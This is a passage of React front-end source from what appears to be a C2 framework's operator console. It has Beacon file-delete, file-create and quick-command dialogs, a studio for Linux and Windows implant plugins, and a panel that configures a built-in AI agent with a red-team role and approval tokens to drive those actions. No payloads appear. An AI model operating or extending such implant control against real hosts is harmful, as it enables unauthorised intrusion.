      {deleteFileOpen && deleteTarget && <div className="modal-back"><div className="modal file-delete-modal"><div className="modal-head"><div><div className="eyebrow">DELETE REMOTE TARGET</div><h2>{deleteTarget.kind === 'dir' ? '删除目录' : '删除文件'}</h2><p className="micro">确认删除吗？删除后不可恢复，请确认目标路径。</p></div><button className="ghost" onClick={() => { setDeleteFileOpen(false); setDeleteTarget(null) }}>关闭</button></div><div className="file-delete-body"><span>目标{deleteTarget.kind === 'dir' ? '目录' : '文件'}</span><code>{deleteTarget.path || '—'}</code><p className="caution">{deleteTarget.kind === 'dir' ? '将递归删除该目录及其内部所有内容。确认后立即关闭弹窗，Beacon 执行成功并返回结果后自动刷新目录。' : '该操作会直接在当前 Beacon 上删除目标文件。确认后立即关闭弹窗，Beacon 执行成功并返回结果后自动刷新目录。'}</p></div><div className="modal-actions"><button className="ghost" onClick={() => { setDeleteFileOpen(false); setDeleteTarget(null) }}>取消</button><button className="ghost danger" onClick={deleteSelectedFile}>确认删除</button></div></div></div>}
      {createFileOpen && <div className="modal-back"><div className="modal file-create-modal"><div className="modal-head"><div><div className="eyebrow">CREATE REMOTE FILE</div><h2>新建文件</h2><p className="micro">在指定目录创建文本文件；同名文件会被覆盖。</p></div><button className="ghost" onClick={() => setCreateFileOpen(false)} disabled={createFileBusy}>关闭</button></div><div className="file-create-body"><label>目标目录 / 路径<input value={createFileDir} onChange={e => setCreateFileDir(e.target.value)} placeholder="例如 /tmp 或 ." /></label><label>文件名<input value={createFileName} onChange={e => setCreateFileName(e.target.value)} placeholder="例如 hello.txt" autoFocus /></label><div className="file-create-preview"><span>完整路径</span><code>{(() => { const dir = (createFileDir.trim() || '.').replace(/\/+$/, ''); const name = createFileName.trim().replace(/^\/+/, ''); return dir === '/' ? `/${name}` : `${dir}/${name}` })()}</code></div><label>文件内容<textarea className="file-create-content" value={createFileContent} onChange={e => setCreateFileContent(e.target.value)} placeholder="输入新文件内容…" spellCheck={false} /></label></div><div className="modal-actions"><button className="ghost" onClick={() => setCreateFileOpen(false)} disabled={createFileBusy}>取消</button><button className="primary" onClick={createTargetFile} disabled={createFileBusy || !createFileName.trim()}>{createFileBusy ? '创建中…' : '创建并写入'}</button></div></div></div>}
    </KeepAlivePane>
    <KeepAlivePane active={tab === 'control'} baseClass="beacon-tab-pane"><div className="beacon-control-page">{controlPanel}</div></KeepAlivePane>
    {quickDialog && <div className="modal-back"><div className="modal quick-action-modal"><div className="modal-head"><div><div className="eyebrow">QUICK COMMAND / {quickDialog.command}</div><h2>{quickDialog.label}</h2><p className="dim">{quickDialog.description}</p></div><button className="ghost" onClick={() => setQuickDialog(null)}>关闭</button></div>
      <div className="quick-modal-body">
        {quickDialog.params?.length > 0 ? <div className="quick-param-list">{quickDialog.params.map((param, index) => <label key={param.key}><div className="quick-param-label"><span>{param.label}</span><small>{param.hint}</small></div>{param.type === 'select' ? <select value={String(quickValues[param.key] ?? '')} onChange={e => setQuickValues(prev => ({ ...prev, [param.key]: e.target.value }))} autoFocus={index === 0}>{(param.options || []).map(option => <option key={option.value} value={option.value}>{option.label || option.value}</option>)}</select> : param.type === 'checkbox' ? <input type="checkbox" className="quick-checkbox" checked={Boolean(quickValues[param.key])} onChange={e => setQuickValues(prev => ({ ...prev, [param.key]: e.target.checked }))} /> : param.type === 'textarea' ? <textarea value={quickValues[param.key] ?? ''} onChange={e => setQuickValues(prev => ({ ...prev, [param.key]: e.target.value }))} autoFocus={index === 0} /> : <input type={param.type === 'number' ? 'number' : 'text'} value={quickValues[param.key] ?? ''} onChange={e => setQuickValues(prev => ({ ...prev, [param.key]: e.target.value }))} autoFocus={index === 0} />}</label>)}</div> : <div className="quick-no-params">该命令不需要参数，点击执行后将发送到当前 Beacon 命令窗口。</div>}
        <div className="quick-command-preview"><span>即将下发</span><code>{quickCommand}</code></div>
      </div>
      <div className="modal-actions"><button className="ghost" onClick={() => setQuickDialog(null)}>取消</button><button className="primary" onClick={executeQuick} disabled={busy}>执行并发送到命令窗口</button></div>
    </div></div>}
  </div>
}

function Plugins({ plugins, refresh }) {
  const [category, setCategory] = useState('linux')
  const [serverKind, setServerKind] = useState('server')
  const [selected, setSelected] = useState(null)
  const [source, setSource] = useState('')
  const [name, setName] = useState('')
  const [msg, setMsg] = useState('')
  const [createMode, setCreateMode] = useState('')
  const [newName, setNewName] = useState('')
  const [newCommand, setNewCommand] = useState('')
  const [createMsg, setCreateMsg] = useState('')
  const [viewMode, setViewMode] = useState('source')
  const [helpInfo, setHelpInfo] = useState(null)
  const [helpRaw, setHelpRaw] = useState('')
  const [helpEditing, setHelpEditing] = useState(false)
  const [helpMsg, setHelpMsg] = useState('')
  const serverPlugins = plugins.filter(p => p.kind === 'server')
  const transportPlugins = plugins.filter(p => p.kind === 'transport')
  const list = category === 'server' ? [...serverPlugins, ...transportPlugins] : plugins.filter(p => p.kind === 'implant' && p.platform === category)
  const linuxCount = plugins.filter(p => p.kind === 'implant' && p.platform === 'linux').length
  const windowsCount = plugins.filter(p => p.kind === 'implant' && p.platform === 'windows').length
  const serverCount = serverPlugins.length
  const transportCount = transportPlugins.length
  const applyHelpDetail = (data, keepEditing = false) => {
    setHelpInfo({
      help: data?.help || {},
      help_raw: data?.help_raw || '',
      help_path: data?.help_path || '',
      help_source: data?.help_source || data?.help?.help_source || data?.help?.source || '',
      help_valid: data?.help_valid !== false,
      help_error: data?.help_error || '',
      help_exists: Boolean(data?.help_exists),
      quick: Array.isArray(data?.quick) ? data.quick : (data?.help?.quick || []),
    })
    setHelpRaw(data?.help_raw || '')
    if (!keepEditing) setHelpEditing(false)
  }
  const openByName = async (targetKind, targetName) => {
    const data = await action('plugin.show', { kind: targetKind, name: targetName })
    setSelected({ kind: targetKind, name: targetName }); setSource(data.source); setName(targetName); setMsg('')
    setViewMode('source'); setHelpEditing(false); setHelpMsg('')
    applyHelpDetail(data)
  }
  const open = async (p) => openByName(p.kind, p.name)
  const save = async () => {
    try {
      await action('plugin.save', { kind: selected.kind, name, source })
      if (selected.name !== name) await action('plugin.delete', { kind: selected.kind, name: selected.name })
      setSelected({ kind: selected.kind, name })
      setMsg('已保存并热重载')
      const detail = await action('plugin.show', { kind: selected.kind, name })
      applyHelpDetail(detail)
      await refresh()
    } catch (err) { setMsg(err.message) }
  }
  const saveHelp = async () => {
    let parsed
    try {
      parsed = JSON.parse(helpRaw)
    } catch (err) {
      setHelpMsg('Help JSON 解析失败：' + err.message)
      return
    }
    try {
      const data = await action('plugin.help.save', { kind: selected.kind, name: selected.name, help: parsed })
      applyHelpDetail(data)
      setHelpMsg('Help 已保存，快速操作将在约 1 秒内自动更新')
      await refresh()
    } catch (err) { setHelpMsg(err.message) }
  }
  const resetHelp = async () => {
    try {
      const data = await action('plugin.help.reset', { kind: selected.kind, name: selected.name })
      applyHelpDetail(data)
      setHelpMsg('已删除同目录 Help，回退到旧帮助或自动生成帮助')
      await refresh()
    } catch (err) { setHelpMsg(err.message) }
  }
  const switchCategory = (nextCategory) => {
    setCategory(nextCategory); setSelected(null); setSource(''); setName(''); setMsg('')
    setViewMode('source'); setHelpInfo(null); setHelpRaw(''); setHelpEditing(false); setHelpMsg('')
  }
  const startCreate = (mode) => {
    setCreateMode(mode); setNewName(''); setNewCommand(''); setCreateMsg('')
  }
  const createManual = async () => {
    if (!newName.trim()) { setCreateMsg('请输入插件名称'); return }
    const pluginKind = category === 'server' ? serverKind : 'implant'
    const prefix = category === 'linux' ? 'l' : category === 'windows' ? 'w' : ''
    let pluginName = newName.trim()
    if (pluginKind === 'implant' && !pluginName.includes('/')) pluginName = `${category}/${pluginName}`
    let command = newCommand.trim()
    if (pluginKind === 'implant' && command && !command.startsWith(prefix)) command = prefix + command
    try {
      const data = await action('plugin.create', { kind: pluginKind, name: pluginName, command, platform: category === 'server' ? 'all' : category })
      setCreateMode(''); setCreateMsg(''); await refresh(); await openByName(pluginKind, data.name)
      setMsg(`已创建 ${category === 'server' ? '服务端' : category === 'linux' ? 'Linux' : 'Windows'} 插件：${data.name}`)
    } catch (err) { setCreateMsg(err.message) }
  }
  return <div className="page">
    <header className="page-head"><div><div className="eyebrow">PLUGIN STUDIO</div><h1>插件</h1><p>Linux / Windows 植入插件分区管理；服务端与传输插件统一在服务端分类中展示，支持人工创建、编辑和热重载。</p></div><button className="ghost" onClick={refresh}>刷新目录</button></header>
    {msg && <Banner text={msg} />}
    <div className="plugin-layout">
      <Panel title="插件目录" eyebrow="CATALOG">
        <div className="plugin-kind-tabs platform-tabs">
          <button className={`plugin-kind-tab ${category === 'linux' ? 'active' : ''}`} onClick={() => switchCategory('linux')}><span>Linux 插件</span><small>{linuxCount}</small></button>
          <button className={`plugin-kind-tab ${category === 'windows' ? 'active' : ''}`} onClick={() => switchCategory('windows')}><span>Windows 插件</span><small>{windowsCount}</small></button>
          <button className={`plugin-kind-tab server-tab ${category === 'server' ? 'active' : ''}`} onClick={() => switchCategory('server')}><span>服务端 / 传输</span><small>{serverCount + transportCount}</small></button>
        </div>
        <div className="plugin-actions">
          <button className="primary" onClick={() => startCreate('manual')}>＋ 新建插件</button>
        </div>
        <div className="plugin-category-note">{category === 'linux' ? '仅显示 Linux 植入插件' : category === 'windows' ? '仅显示 Windows 植入插件' : `服务端 ${serverCount} 个 · 传输 ${transportCount} 个`} · 共 {list.length} 个</div>
        <div className="plugin-list">{list.map(p => <button key={`${p.kind}:${p.name}`} className={`plugin-row ${selected?.name === p.name && selected?.kind === p.kind ? 'active' : ''}`} onClick={() => open(p)}><span className="plugin-kind">{p.kind === 'server' ? '服务端' : p.kind === 'transport' ? '传输' : p.platform === 'linux' ? 'Linux' : p.platform === 'windows' ? 'Windows' : '植入'}</span><strong>{p.display_name || p.name}</strong><code>{p.commands?.join(', ') || p.name}</code>{p.error && <small className="error">{p.error}</small>}</button>)}{!list.length && <div className="empty">当前分类暂无插件</div>}</div>
      </Panel>
      <Panel title={selected ? `${selected.kind} / ${selected.name}${viewMode === 'help' ? ' · Help' : ''}` : '插件源码'} eyebrow="EDITOR" right={selected ? <div className="quick-buttons plugin-editor-tabs"><button className={`ghost ${viewMode === 'source' ? 'active' : ''}`} onClick={() => setViewMode('source')}>插件源码</button><button className={`ghost ${viewMode === 'help' ? 'active' : ''}`} onClick={() => { setViewMode('help'); setHelpEditing(false); setHelpMsg('') }}>查看 Help</button></div> : null}>{selected ? (viewMode === 'source' ? <><input className="plugin-name" value={name} onChange={e => setName(e.target.value)} /><PythonEditor value={source} onChange={setSource} className="plugin-editor-syntax" height="600px" /><div className="modal-actions"><button className="ghost" onClick={() => open(selected)}>还原</button><button className="primary" onClick={save}>保存并热重载</button></div></> : <div className="plugin-help-view">
        <div className="plugin-help-toolbar">
          <span className={`help-source-badge ${helpInfo?.help_source === 'sidecar_help' ? 'sidecar' : ''}`}>{helpInfo?.help_source === 'sidecar_help' ? '同目录 Help' : helpInfo?.help_source === 'server_help_catalog' ? '旧中央帮助' : '自动生成帮助'}</span>
          <code title={helpInfo?.help_path || ''}>{helpInfo?.help_path || '—'}</code>
          <div className="quick-buttons">
            {!helpEditing && <button className="ghost" onClick={() => { setHelpRaw(helpInfo?.help_raw || ''); setHelpEditing(true); setHelpMsg('') }}>编辑 Help</button>}
            {!helpEditing && helpInfo?.help_exists && <button className="ghost danger" onClick={resetHelp}>删除同目录 Help</button>}
          </div>
        </div>
        {helpMsg && <Banner text={helpMsg} />}
        {helpInfo?.help_valid === false && helpInfo?.help_error && <Banner text={`Help 文件无效：${helpInfo.help_error}`} tone="error" />}
        {helpEditing ? <>
          <div className="hint">直接编辑同目录 <code>{helpInfo?.help_path || '<插件名>.help.json'}</code>；valid 后点击“保存 Help”，保存成功即热更新 Help、AI 查询和快速操作。</div>
          <textarea className="help-json-editor" value={helpRaw} onChange={e => setHelpRaw(e.target.value)} spellCheck={false} />
          <div className="modal-actions"><button className="ghost" onClick={() => { setHelpEditing(false); setHelpRaw(helpInfo?.help_raw || ''); setHelpMsg('') }}>取消</button><button className="primary" onClick={saveHelp}>保存 Help</button></div>
        </> : <>
          {!helpInfo?.help_exists && <div className="hint">当前还没有同目录 Help 文件；点击“编辑 Help”并保存后会创建 {helpInfo?.help_path || '<插件名>.help.json'}。保存前快速操作使用旧帮助或自动帮助。</div>}
          <div className="plugin-help-summary"><span className="micro">SUMMARY</span><strong>{helpInfo?.help?.summary || '—'}</strong></div>
          <div className="plugin-help-usage"><span className="micro">USAGE</span><code>{helpInfo?.help?.usage || '—'}</code></div>
          <div className="plugin-help-section"><div className="subhead"><span>参数</span><small>{(helpInfo?.help?.args || []).length}</small></div>{(helpInfo?.help?.args || []).length ? <div className="plugin-help-args">{(helpInfo?.help?.args || []).map(arg => <div className="plugin-help-arg-row" key={arg.name}><code>{arg.name}</code><strong>{arg.label || arg.name}</strong><span>{arg.description || arg.hint || '—'}</span><small>{arg.required ? '必填' : '可选'} · {arg.type || 'text'}</small></div>)}</div> : <div className="empty">没有声明参数</div>}</div>
          <div className="plugin-help-section"><div className="subhead"><span>示例</span><small>{(helpInfo?.help?.examples || []).length}</small></div>{(helpInfo?.help?.examples || []).length ? <pre className="plugin-help-examples">{(helpInfo?.help?.examples || []).join('\n')}</pre> : <div className="empty">暂无示例</div>}</div>
          {helpInfo?.help?.notes && <div className="plugin-help-section"><div className="subhead"><span>注意事项</span></div><div className="hint">{helpInfo.help.notes}</div></div>}
          <div className="plugin-help-section"><div className="subhead"><span>快速操作预览</span><small>{(helpInfo?.quick || []).length}</small></div>{(helpInfo?.quick || []).length ? <div className="plugin-help-quick-list">{(helpInfo.quick || []).map((quick, index) => <div className="plugin-help-quick-row" key={`${quick.module||'other'}:${quick.label}:${index}`}><span className="quick-category">{quick.module_label || quick.module || '其他'}</span><strong>{quick.label}</strong><code>{quick.command_template}</code><small>{(quick.params || []).map(param => `${param.label || param.name}(${param.type || 'text'})`).join(' · ') || '无参数'}</small></div>)}</div> : <div className="empty">该 Help 尚未声明 quick 快速操作</div>}</div>
        </>}
      </div>) : <div className="empty">选择左侧插件查看源码与 Help，或点击“新建插件”。</div>}</Panel>
    </div>
    {createMode && <div className="modal-back"><div className="modal plugin-create-modal"><div className="modal-head"><div><div className="eyebrow">PLUGIN TEMPLATE</div><h2>新建{category === 'linux' ? 'Linux 插件' : category === 'windows' ? 'Windows 插件' : serverKind === 'transport' ? '传输插件' : '服务端插件'}</h2></div><button className="ghost" onClick={() => setCreateMode('')}>关闭</button></div>
      <div className="create-form">
        {category === 'server' && <label><span>插件类型</span><select value={serverKind} onChange={e => setServerKind(e.target.value)}><option value="server">服务端插件</option><option value="transport">传输插件</option></select></label>}
        <label><span>插件名称</span><input value={newName} onChange={e => setNewName(e.target.value)} placeholder={category === 'server' ? (serverKind === 'transport' ? '例如 my_transport' : '例如 my_server_plugin') : '例如 my_command'} /></label>
        <label><span>基础命令名（可选，自动加 l/w 前缀）</span><input value={newCommand} onChange={e => setNewCommand(e.target.value)} placeholder={category === 'server' ? '例如 server.my_command' : '例如 cd'} /></label>
        {createMsg && <div className="create-msg">{createMsg}</div>}
        <div className="modal-actions"><button className="ghost" onClick={() => setCreateMode('')}>取消</button><button className="primary" onClick={createManual}>创建模板并打开</button></div>
      </div>
    </div></div>}
  </div>
}

const AI_GUIDE_DEFAULT = {
  SERVER_URL: 'http://127.0.0.1:61324', SERVER_SCHEME: 'http', SERVER_HOST: '127.0.0.1', SERVER_PORT: '61324',
  LOCAL_WEB_URL: 'http://127.0.0.1:61323', PROJECT_DIR: '.', AI_CLIENT: 'clients/ai/client_ai.py',
  HUMAN_TOKEN: '<Human Token>', AI_WORKER_TOKEN: '<AI Worker Token>', AI_APPROVAL_TOKEN: '<AI Approval Token>',
}

const AI_GUIDE_CONTEXT_FIELDS = [
  ['server_url', '服务端控制 API', 'http://127.0.0.1:61324'],
  ['local_web_url', '本地 Web 客户端', 'http://127.0.0.1:61323'],
  ['project_dir', '项目目录', '客户端自动获取，获取不到时手填'],
  ['ai_client', 'AI 客户端路径', 'clients/ai/client_ai.py'],
  ['human_token', 'Human Token', '填写 Human Token'],
  ['ai_worker_token', 'AI Worker Token', '填写 AI Worker Token'],
  ['ai_approval_token', 'AI Approval Token', '填写 AI Approval Token'],
]

function loadGuideOverrides() {
  try { return JSON.parse(localStorage.getItem('pyexec_ai_guide_context') || '{}') || {} } catch { return {} }
}

function renderAIGuide(template, context) {
  const values = { ...AI_GUIDE_DEFAULT }
  for (const [key, value] of Object.entries(context || {})) values[key.toUpperCase()] = String(value ?? '')
  return String(template || AI_GUIDE_TEXT).replace(/\{\{([A-Z0-9_]+)\}\}/g, (match, key) => values[key] ?? match)
}

function AIGuide() {
  const [context, setContext] = useState(null)
  const [serverGuide, setServerGuide] = useState(AI_GUIDE_TEXT)
  const [overrides, setOverrides] = useState(loadGuideOverrides)
  const [loadMsg, setLoadMsg] = useState('')
  const [template, setTemplate] = useState(() => localStorage.getItem(AI_GUIDE_STORAGE_KEY) || AI_GUIDE_TEXT)
  const [draft, setDraft] = useState(template)
  const [editing, setEditing] = useState(false)
  const [markdownMode, setMarkdownMode] = useState(true)
  const [saveMsg, setSaveMsg] = useState('')
  useEffect(() => {
    fetch('/api/ai-guide-context', { headers: { 'X-Client-Key': sessionStorage.getItem('pyexec_token') || '' } })
      .then(r => { if (!r.ok) throw new Error(`HTTP ${r.status}`); return r.json() })
      .then(data => {
        setContext(data)
        const canonical = String(data?.guide_text || AI_GUIDE_TEXT)
        setServerGuide(canonical)
        // Use the server-side canonical manual unless the operator has
        // explicitly saved a local edited template.
        if (!localStorage.getItem(AI_GUIDE_STORAGE_KEY)) {
          setTemplate(canonical)
          setDraft(canonical)
        }
      })
      .catch(err => setLoadMsg(err.message))
  }, [])
  const mergedContext = useMemo(() => {
    const merged = { ...AI_GUIDE_DEFAULT, ...(context || {}), ...overrides }
    try {
      const url = new URL(String(merged.server_url || merged.SERVER_URL || ''))
      merged.server_scheme = url.protocol.replace(':', '') || merged.server_scheme
      merged.server_host = url.hostname || merged.server_host
      merged.server_port = url.port || (url.protocol === 'https:' ? '443' : '80')
    } catch { /* keep manually provided values */ }
    return merged
  }, [context, overrides])
  const text = useMemo(() => renderAIGuide(template || serverGuide, mergedContext), [template, serverGuide, mergedContext])
  const markdownText = useMemo(() => text.replace(/^([一二三四五六七八九十]+(?:-[A-Z])?、.*)$/gm, '## $1'), [text])
  const updateGuideContext = (key, value) => {
    const next = { ...overrides, [key]: value }
    setOverrides(next)
    localStorage.setItem('pyexec_ai_guide_context', JSON.stringify(next))
  }
  const guideValue = (key) => String(overrides[key] ?? context?.[key] ?? AI_GUIDE_DEFAULT[key.toUpperCase()] ?? '')
  const clearGuideOverrides = () => { setOverrides({}); localStorage.removeItem('pyexec_ai_guide_context'); setSaveMsg('已清空手填动态值，重新使用客户端自动获取值') }
  const startEdit = () => { setDraft(template || serverGuide); setEditing(true); setMarkdownMode(false); setSaveMsg('') }
  const saveEdit = () => { setTemplate(draft); localStorage.setItem(AI_GUIDE_STORAGE_KEY, draft); setEditing(false); setSaveMsg('教程模板已保存') }
  const cancelEdit = () => { setDraft(template || serverGuide); setEditing(false) }
  const resetTemplate = () => { setDraft(serverGuide); setTemplate(serverGuide); localStorage.removeItem(AI_GUIDE_STORAGE_KEY); setSaveMsg('已恢复服务端默认手册') }
  return <div className="page ai-guide-page">
    <header className="page-head"><div><div className="eyebrow">AI INTEGRATION MANUAL</div><h1>AI 教程<span>_</span></h1><p>面向外部 AI 模型与内置 AI Agent 的精简操作入口：说明角色与双 Token 审批、核心工作流和安全边界。完整 Action 参数、请求示例与目标插件用法由 AI 按需调用 ai.help.categories / ai.help.tools / ai.help.get 查询，避免把冗长目录塞进初始提示。服务端地址会自动填入，Token 不会由接口返回。</p>{loadMsg && <span className="hint">动态上下文加载失败：{loadMsg}</span>}{saveMsg && <span className="hint">{saveMsg}</span>}</div>
      <div className="ai-guide-actions">{editing ? <><button className="ghost" onClick={resetTemplate}>恢复默认</button><button className="ghost" onClick={cancelEdit}>取消</button><button className="primary" onClick={saveEdit}>保存教程</button></> : <><button className="ghost" onClick={() => setMarkdownMode(prev => !prev)}>{markdownMode ? '显示原文' : 'Markdown 渲染'}</button><button className="ghost" onClick={startEdit}>编辑教程</button><CopyButton text={text}>复制 AI 教程</CopyButton></>}</div>
    </header>
    <Panel title="动态上下文" eyebrow="AUTO FILL / MANUAL OVERRIDE" right={<button className="ghost" onClick={clearGuideOverrides}>清空手填值</button>}>
      <div className="ai-guide-context-panel">
        <div className="ai-guide-context-hint">服务端地址和端口会自动填入；三类 Token 出于安全原因不会自动返回，请在此手动填写。修改会保存到本机浏览器。</div>
        <div className="ai-guide-context-grid">
          {AI_GUIDE_CONTEXT_FIELDS.map(([key, label, placeholder]) => <label key={key}><span>{label}</span><input value={guideValue(key)} onChange={e => updateGuideContext(key, e.target.value)} placeholder={placeholder} autoComplete="off" spellCheck={false} /></label>)}
        </div>
      </div>
    </Panel>
    <Panel title={editing ? 'AI 对接手册（编辑模板）' : 'AI 对接手册'} eyebrow={editing ? 'TEMPLATE EDITOR / PLACEHOLDERS' : 'COPY-READY PROMPT / DYNAMIC CONTEXT'}>
      {editing ? <><textarea className="ai-guide-editor" value={draft} onChange={e => setDraft(e.target.value)} spellCheck={false} /><div className="ai-guide-placeholder-hint">{`编辑模式只显示原文和占位符：{{SERVER_URL}} {{SERVER_SCHEME}} {{SERVER_HOST}} {{SERVER_PORT}} {{LOCAL_WEB_URL}} {{PROJECT_DIR}} {{AI_CLIENT}} {{HUMAN_TOKEN}} {{AI_WORKER_TOKEN}} {{AI_APPROVAL_TOKEN}}。保存后自动替换。`}</div></> : markdownMode ? <div className="ai-guide-markdown"><ReactMarkdown remarkPlugins={[remarkGfm, remarkBreaks]} components={{ a: ({ node, ...props }) => <a {...props} target="_blank" rel="noreferrer" /> }}>{markdownText}</ReactMarkdown></div> : <pre className="ai-guide-text">{text}</pre>}
    </Panel>
  </div>
}


const AGENT_WELCOME = { role: 'assistant', content: 'AI Agent 已就绪。我可以像操作员一样调用控制面 Action：编辑 Beacon、载荷模板和插件，执行任务，管理分组、代理和文件；遇到不熟悉的工具会先查询 ai.help.*，审批由独立审批 Token 处理。' }

function AIAgent({ onOpenApprovals }) {
  const [config, setConfig] = useState(null)
  const [memory, setMemory] = useState([])
  const [loading, setLoading] = useState(true)
  const [error, setError] = useState('')
  const [baseUrl, setBaseUrl] = useState('https://api.deepseek.com')
  const [apiKey, setApiKey] = useState('')
  const [model, setModel] = useState('deepseek-flash')
  const [thinking, setThinking] = useState('max')
  const [rolePrompt, setRolePrompt] = useState('你是 PyExec2 的内置 C2 Agent。优先使用只读操作确认状态；执行写操作前说明目的；以实际工具返回结果为准，不要编造。')
  const [compatMode, setCompatMode] = useState('openai')
  const [models, setModels] = useState([])
  const [modelBusy, setModelBusy] = useState(false)
  const [testBusy, setTestBusy] = useState(false)
  const [testResult, setTestResult] = useState(null)
  const [chatMarkdown, setChatMarkdown] = useState(true)
  const [approvalMode, setApprovalMode] = useState('ai')
  const [queue, setQueue] = useState([])
  const [pendingApproval, setPendingApproval] = useState(null)
  const [serverApprovalWait, setServerApprovalWait] = useState(null)
  const [liveStatus, setLiveStatus] = useState('')
  const [liveEvents, setLiveEvents] = useState([])
  const queueRef = useRef([])
  const busyRef = useRef(false)
  const runSeqRef = useRef(0)
  const currentRunIdRef = useRef('')
  const abortRef = useRef(null)
  const approvalInflightRef = useRef(false)
  const messagesRef = useRef([])
  const chatLogRef = useRef(null)
  const traceRef = useRef(null)
  const chatFollowRef = useRef(true)
  const traceFollowRef = useRef(true)
  const chatLastTopRef = useRef(0)
  const traceLastTopRef = useRef(0)
  const [memoryModalOpen, setMemoryModalOpen] = useState(false)
  const [memoryModalItem, setMemoryModalItem] = useState(null)
  const [memoryTitle, setMemoryTitle] = useState('')
  const [memoryContent, setMemoryContent] = useState('')
  const [memoryBusy, setMemoryBusy] = useState(false)
  const [messages, setMessages] = useState([AGENT_WELCOME])
  const [input, setInput] = useState('')
  const [busy, setBusy] = useState(false)
  const [configMsg, setConfigMsg] = useState('')
  const [settingsOpen, setSettingsOpen] = useState(false)
  const [resetOpen, setResetOpen] = useState(false)
  const [resetBusy, setResetBusy] = useState(false)
  const [skillNotes, setSkillNotes] = useState([])
  const authHeaders = () => ({ 'X-Client-Key': sessionStorage.getItem('pyexec_token') || '' })
  const localJson = async (url, options = {}) => {
    const res = await fetch(url, { ...options, headers: { ...authHeaders(), ...(options.headers || {}) } })
    const data = await res.json().catch(() => ({}))
    if (!res.ok) throw new Error(data.error || `HTTP ${res.status}`)
    return data
  }
  const loadAgent = async () => {
    setLoading(true); setError(''); setConfig(null)
    try {
      // Config must load independently: a missing notebook/memory endpoint must
      // never send the user back to the API-key setup screen.
      const c = await localJson('/api/ai-agent/config')
      setConfig(c)
      setBaseUrl(c.base_url || 'https://api.deepseek.com'); setModel(c.model || 'deepseek-flash'); setThinking(c.thinking || 'max'); setCompatMode(c.compat_mode === 'claude' ? 'claude' : 'openai'); setApprovalMode(['human','ai'].includes(c.approval_mode) ? c.approval_mode : 'ai'); setRolePrompt(c.role_prompt || '')
      try { const m = await localJson('/api/ai-agent/memory'); setMemory(m.items || []) } catch { setMemory([]) }
      try { const n = await localJson('/api/notebooks'); setSkillNotes((n.items || []).filter(item => item.category === 'redteam')) } catch { setSkillNotes([]) }
    } catch (err) { setError(err.message); setConfig(null) } finally { setLoading(false) }
  }
  useEffect(() => { loadAgent() }, [])
  useEffect(() => { messagesRef.current = messages }, [messages])
  const appendChatMessage = (message) => { const next = [...messagesRef.current, message]; messagesRef.current = next; setMessages(next) }
  const isNearBottom = (element, threshold = 24) => !!element && element.scrollHeight - element.scrollTop - element.clientHeight <= threshold
  const updateFollowState = (event, followRef, lastTopRef) => {
    const element = event.currentTarget
    const top = element.scrollTop
    if (top < lastTopRef.current - 1) followRef.current = false
    else if (isNearBottom(element)) followRef.current = true
    lastTopRef.current = top
  }
  const onChatScroll = (event) => updateFollowState(event, chatFollowRef, chatLastTopRef)
  const onTraceScroll = (event) => updateFollowState(event, traceFollowRef, traceLastTopRef)
  useEffect(() => {
    const element = chatLogRef.current
    if (!element || !chatFollowRef.current) return
    requestAnimationFrame(() => { if (chatFollowRef.current) element.scrollTop = element.scrollHeight })
  }, [messages, liveStatus, busy])
  useEffect(() => {
    const element = traceRef.current
    if (!element || !traceFollowRef.current) return
    requestAnimationFrame(() => { if (traceFollowRef.current) element.scrollTop = element.scrollHeight })
  }, [messages, liveEvents, liveStatus])
  const saveConfig = async () => {
    setConfigMsg('')
    try {
      const saved = await localJson('/api/ai-agent/config', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ base_url: baseUrl.trim() || 'https://api.deepseek.com', api_key: apiKey, model, thinking, compat_mode: compatMode, approval_mode: approvalMode, role_prompt: rolePrompt }) })
      setConfig(saved); setApiKey(''); setConfigMsg('设置已保存')
    } catch (err) { setConfigMsg(err.message) }
  }
  const fetchModels = async () => {
    if (!baseUrl.trim()) { setConfigMsg('请先填写 Base URL'); return }
    setModelBusy(true); setConfigMsg('')
    try {
      const data = await localJson('/api/ai-agent/models', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ base_url: baseUrl.trim(), api_key: apiKey, compat_mode: compatMode }) })
      const list = data.models || []
      setModels(list)
      if (list.length && !list.includes(model)) setModel(list[0])
      setConfigMsg(list.length ? `自动获取到 ${list.length} 个模型` : '接口没有返回模型列表')
    } catch (err) { setConfigMsg(err.message) } finally { setModelBusy(false) }
  }
  const testConnection = async () => {
    if (!baseUrl.trim()) { setConfigMsg('请先填写 Base URL'); return }
    setTestBusy(true); setTestResult(null); setConfigMsg('')
    try {
      const data = await localJson('/api/ai-agent/test', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ base_url: baseUrl.trim() || 'https://api.deepseek.com', api_key: apiKey, model, thinking, compat_mode: compatMode, approval_mode: approvalMode, role_prompt: rolePrompt }) })
      setTestResult(data)
      setConfigMsg(data.connected ? 'AI 真实回复验证通过' : 'AI 已回复，但没有回复“连接成功”')
    } catch (err) {
      setTestResult({ ok: false, connected: false, error: err.message })
      setConfigMsg(err.message)
    } finally { setTestBusy(false) }
  }
  const openMemoryModal = (item = null) => {
    setMemoryModalItem(item); setMemoryTitle(item?.title || ''); setMemoryContent(item?.content || ''); setMemoryModalOpen(true); setConfigMsg('')
  }
  const openMemoryManager = () => {
    const first = memory[0] || null
    openMemoryModal(first)
  }
  const newMemory = () => { setMemoryModalItem(null); setMemoryTitle(''); setMemoryContent(''); setConfigMsg('') }
  const saveMemoryModal = async () => {
    if (!memoryContent.trim()) { setConfigMsg('记忆内容不能为空'); return }
    setMemoryBusy(true); setConfigMsg('')
    try {
      const body = { title: memoryTitle.trim(), content: memoryContent.trim() }
      let savedItem
      if (memoryModalItem) {
        const saved = await localJson(`/api/ai-agent/memory/${memoryModalItem.id}`, { method: 'PUT', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) })
        savedItem = saved.item
        setMemory(prev => prev.map(row => row.id === memoryModalItem.id ? savedItem : row))
      } else {
        const saved = await localJson('/api/ai-agent/memory', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) })
        savedItem = saved.item
        setMemory(prev => [...prev, savedItem].slice(-200))
      }
      setMemoryModalItem(savedItem); setMemoryTitle(savedItem.title || ''); setMemoryContent(savedItem.content || '')
      setConfigMsg(memoryModalItem ? '记忆已更新' : '记忆已添加')
    } catch (err) { setConfigMsg(err.message) } finally { setMemoryBusy(false) }
  }
  const deleteMemory = async (item) => {
    try {
